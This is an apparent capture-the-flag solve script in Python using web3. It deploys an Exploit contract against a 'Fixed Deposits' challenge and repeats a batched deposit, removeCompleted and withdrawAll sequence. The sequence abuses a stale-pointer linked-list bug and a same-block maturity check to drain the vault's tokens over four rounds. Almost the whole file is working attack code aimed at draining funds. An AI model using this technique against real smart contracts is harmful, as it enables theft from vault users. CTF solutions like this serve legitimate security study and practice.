#!/usr/bin/env python3
"""
Fixed Deposits CTF - No-Warp Exploit
Usage:
    python solve2.py
    python solve2.py <rpc_url> <private_key> <challenge_address>

Strategy:
    Deploys an Exploit contract that batches deposit + removeCompleted +
    withdrawAll in a SINGLE transaction, so maturity == block.timestamp
    is valid (same block) and immediately settleable.

    The linked-list stale-previousNode bug leaves N-1 deposits in the live
    list after removeCompleted(); withdrawAll() recovers their principal.

    Each attack() call ~doubles the player's balance.
    4 calls drain the vault below the 250k solve threshold.
"""

import json
import os
import sys
from web3 import Web3

DEFAULT_RPC_URL     = "http://localhost:8545"
DEFAULT_CHALLENGE_ADDR = "0xB7b5C0370f3f3A6F879F112c854bfA858B7d8c2E"
PRIVATE_KEY_ENV_VAR = "CTF_PLAYER_PRIVATE_KEY"
RPC_URL_ENV_VAR = "CTF_RPC_URL"

DEPOSITS_PER_ROUND = 20   # higher = more of the ghost deposits recovered each round

if len(sys.argv) == 1 and os.environ.get(PRIVATE_KEY_ENV_VAR):
    RPC_URL, PRIVATE_KEY, CHALLENGE_ADDR = (
        os.environ.get(RPC_URL_ENV_VAR, DEFAULT_RPC_URL), os.environ[PRIVATE_KEY_ENV_VAR], DEFAULT_CHALLENGE_ADDR,
    )
elif len(sys.argv) == 4:
    RPC_URL, PRIVATE_KEY, CHALLENGE_ADDR = sys.argv[1], sys.argv[2], sys.argv[3]
else:
    print(
        f"{__doc__}\nEnvironment:\n"
        f"    {PRIVATE_KEY_ENV_VAR}=0x...  # required when private_key is omitted\n"
        f"    {RPC_URL_ENV_VAR}=http://... # optional override for the default RPC placeholder"
    )
    sys.exit(1)

w3 = Web3(Web3.HTTPProvider(RPC_URL))
assert w3.is_connected(), "Cannot connect to RPC"

account = w3.eth.account.from_key(PRIVATE_KEY)
PLAYER  = account.address

# ── ABIs ────────────────────────────────────────────────────────────────────

CHALLENGE_ABI = [
    {"name": "token",               "type": "function", "stateMutability": "view",
     "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "vault",               "type": "function", "stateMutability": "view",
     "inputs": [], "outputs": [{"type": "address"}]},
    {"name": "isSolved",            "type": "function", "stateMutability": "view",
     "inputs": [], "outputs": [{"type": "bool"}]},
    {"name": "vaultInitialBalance", "type": "function", "stateMutability": "view",
     "inputs": [], "outputs": [{"type": "uint256"}]},
    {"name": "settlementCount",     "type": "function", "stateMutability": "view",
     "inputs": [], "outputs": [{"type": "uint8"}]},
]

ERC20_ABI = [
    {"name": "approve",   "type": "function", "stateMutability": "nonpayable",
     "inputs":  [{"name": "spender", "type": "address"}, {"name": "amount", "type": "uint256"}],
     "outputs": [{"type": "bool"}]},
    {"name": "balanceOf", "type": "function", "stateMutability": "view",
     "inputs":  [{"name": "account", "type": "address"}],
     "outputs": [{"type": "uint256"}]},
    {"name": "transfer",  "type": "function", "stateMutability": "nonpayable",
     "inputs":  [{"name": "to", "type": "address"}, {"name": "amount", "type": "uint256"}],
     "outputs": [{"type": "bool"}]},
]

EXPLOIT_ABI = [
    {"name": "attack", "type": "function", "stateMutability": "nonpayable",
     "inputs":  [{"name": "n", "type": "uint256"}, {"name": "createBlocker", "type": "bool"}],
     "outputs": []},
]

# ── Exploit bytecode (compiled from src/Exploit.sol via `forge build`) ──────
# forge build --skip script --skip test && cat out/Exploit.sol/Exploit.json \
#   | python3 -c "import json,sys; print(json.load(sys.stdin)['bytecode']['object'])"

def _load_exploit():
    import os, json as _json
    path = os.path.join(os.path.dirname(__file__), "out", "Exploit.sol", "Exploit.json")
    with open(path) as f:
        d = _json.load(f)
    return d["bytecode"]["object"], d["abi"]

EXPLOIT_BYTECODE, EXPLOIT_FULL_ABI = _load_exploit()

# ── Helpers ──────────────────────────────────────────────────────────────────

def send(fn, label="", gas=6_000_000):
    tx = fn.build_transaction({
        "from":     account.address,
        "nonce":    w3.eth.get_transaction_count(account.address),
        "gas":      gas,
        "gasPrice": w3.eth.gas_price,
        "value":    0,
    })
    signed   = account.sign_transaction(tx)
    tx_hash  = w3.eth.send_raw_transaction(signed.raw_transaction)
    receipt  = w3.eth.wait_for_transaction_receipt(tx_hash)
    ok = receipt.status == 1
    tag = f" [{label}]" if label else ""
    print(f"    tx {tx_hash.hex()[:20]}…{tag} {'OK' if ok else 'REVERTED'}")
    if not ok:
        raise RuntimeError(f"transaction reverted: {tx_hash.hex()}")
    return receipt


def deploy(bytecode, abi, constructor_args):
    contract = w3.eth.contract(abi=abi, bytecode=bytecode)
    tx = contract.constructor(*constructor_args).build_transaction({
        "from":     account.address,
        "nonce":    w3.eth.get_transaction_count(account.address),
        "gas":      5_000_000,
        "gasPrice": w3.eth.gas_price,
    })
    signed  = account.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    if receipt.status != 1:
        raise RuntimeError("contract deployment reverted")
    addr = receipt.contractAddress
    print(f"    deployed at {addr}")
    return w3.eth.contract(address=addr, abi=abi)


def fmt(amount):
    return f"{amount / 10**18:,.4f}"


def status(token, vault_addr, challenge, label):
    pb = token.functions.balanceOf(PLAYER).call()
    vb = token.functions.balanceOf(vault_addr).call()
    sc = challenge.functions.settlementCount().call()
    print(f"  [{label}] player={fmt(pb)}  vault={fmt(vb)}  settlements={sc}")
    return pb, vb


# ── Main ─────────────────────────────────────────────────────────────────────

def main():
    challenge  = w3.eth.contract(
        address=w3.to_checksum_address(CHALLENGE_ADDR), abi=CHALLENGE_ABI)
    token_addr = challenge.functions.token().call()
    vault_addr = challenge.functions.vault().call()
    token      = w3.eth.contract(address=token_addr, abi=ERC20_ABI)

    print(f"[*] Player    : {PLAYER}")
    print(f"[*] Challenge : {challenge.address}")
    print(f"[*] Token     : {token_addr}")
    print(f"[*] Vault     : {vault_addr}")

    initial_vault = challenge.functions.vaultInitialBalance().call()
    target        = initial_vault // 2
    pb, vb = status(token, vault_addr, challenge, "initial")
    print(f"[*] Vault initial : {fmt(initial_vault)}  target < {fmt(target)}")

    # ── Deploy Exploit contract ──────────────────────────────────────────────
    print("[*] Deploying Exploit contract")
    exploit = deploy(
        EXPLOIT_BYTECODE,
        EXPLOIT_FULL_ABI,
        [challenge.address, token_addr, vault_addr],
    )

    # ── 4 attack rounds ──────────────────────────────────────────────────────
    for rnd in range(1, 5):
        print(f"\n[*] === Round {rnd} ===")

        pb = token.functions.balanceOf(PLAYER).call()
        print(f"    Player balance: {fmt(pb)}")

        if pb == 0:
            print("    [!] Player has no tokens — skipping round")
            continue

        # Transfer all player tokens to the Exploit contract
        print(f"    Transferring {fmt(pb)} tokens to Exploit contract")
        send(token.functions.transfer(exploit.address, pb), "transfer to exploit")

        # attack(): deposit N times (maturity=block.timestamp), removeCompleted, withdrawAll
        n             = DEPOSITS_PER_ROUND
        create_blocker = (rnd == 1)
        print(f"    Calling attack(n={n}, createBlocker={create_blocker})")
        send(exploit.functions.attack(n, create_blocker), f"attack R{rnd}", gas=8_000_000)

        pb, vb = status(token, vault_addr, challenge, f"R{rnd} done")

        if vb < target:
            print(f"    Vault already below target!")
            break

    # ── Final check ──────────────────────────────────────────────────────────
    print()
    pb, vb = status(token, vault_addr, challenge, "final")
    solved  = challenge.functions.isSolved().call()
    print(f"[*] isSolved: {solved}")

    if not solved:
        deficit = vb - target
        print(f"[!] Not solved. Vault still {fmt(deficit)} above target.")
        raise SystemExit(1)


if __name__ == "__main__":
    main()
